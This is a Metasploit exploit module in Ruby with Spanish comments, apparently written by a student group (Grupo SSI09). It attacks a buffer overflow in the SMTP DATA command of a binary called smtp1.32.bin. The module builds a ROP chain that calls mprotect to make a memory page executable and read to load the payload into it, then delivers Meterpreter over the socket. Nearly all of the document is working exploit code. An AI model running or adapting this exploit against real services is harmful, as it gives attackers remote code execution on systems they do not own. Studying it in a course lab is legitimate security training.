class MetasploitModule < Msf::Exploit::Remote
  Rank = NormalRanking

  include Msf::Exploit::Remote::Tcp

  def initialize(info = {})
    super(update_info(info,
      'Name'           => 'Buffer overflow SMTP (smtp1.32.bin)',
      'Description'    => %q{
        Desbordamiento de buffer en el comando DATA del servicio SMTP.
        Usa una cadena ROP para ejecutar el payload de Metasploit.
      },
      'Author'         => ['Grupo SSI09'],
      'License'        => MSF_LICENSE,
      'Platform'       => 'linux',
      'Arch'           => ARCH_X86,
      'Payload'        => {
        'Space'    => 1024,  # lo que lee el read de la cadena ROP
        'BadChars' => ''     # el payload va por read, no por el SMTP
      },
      'DefaultOptions' => {
        # esto lo tuvimos que poner porque Meterpreter se moria al cerrar
        # la conexion; con el fork el payload corre en un hijo y aguanta
        'PrependFork' => true
      },
      'Targets'        => [
        [ 'smtp1.32.bin (Linux x86)',
          { 'Offset' => 396 } 
        ]
      ],
      'DefaultTarget'  => 0,
      'DisclosureDate' => '2026-12-10'
    ))

    register_options([
      Opt::RPORT(4209)
    ])
  end

  def exploit
    # direcciones sacadas con nm y ROPgadget
    mprotect = 0x0807eca0
    read     = 0x0807d730
    pop3     = 0x0807fbfc
    page     = 0x08110000
    buf      = 0x08110800

    # mprotect(page, 0x1000, 7): deja la pagina del BSS como RWX
    rop  = [mprotect, pop3, page, 0x1000, 7].pack('V*')
    # read(0, buf, 1024): lee el payload del socket y lo deja en buf
    rop << [read, pop3, 0, buf, 1024].pack('V*')
    # al volver read, saltamos a buf
    rop << [buf].pack('V')

    # la linea vulnerable se lee con scanf(%[^\n]), asi que un \n la corta
    if rop.include?("\x0a")
      fail_with(Failure::BadConfig, 'La cadena ROP tiene un 0x0a')
    end

    connect

    sock.put("MAIL FROM: a\n")
    sock.put("RCPT TO: b\n")
    sock.put("DATA\n")

    sock.put("A" * target['Offset'] + rop + "\n")
    sock.put(".\n")

    # esperamos un poco y mandamos el payload aparte, para que no lo lea  el scanf y lo recoja el read de la cadena ROP
    Rex.sleep(1)
    sock.put(payload.encoded)

    handler

    # esperamos a que termine de descargarse la stage de Meterpreter
    Rex.sleep(20)
  end
end
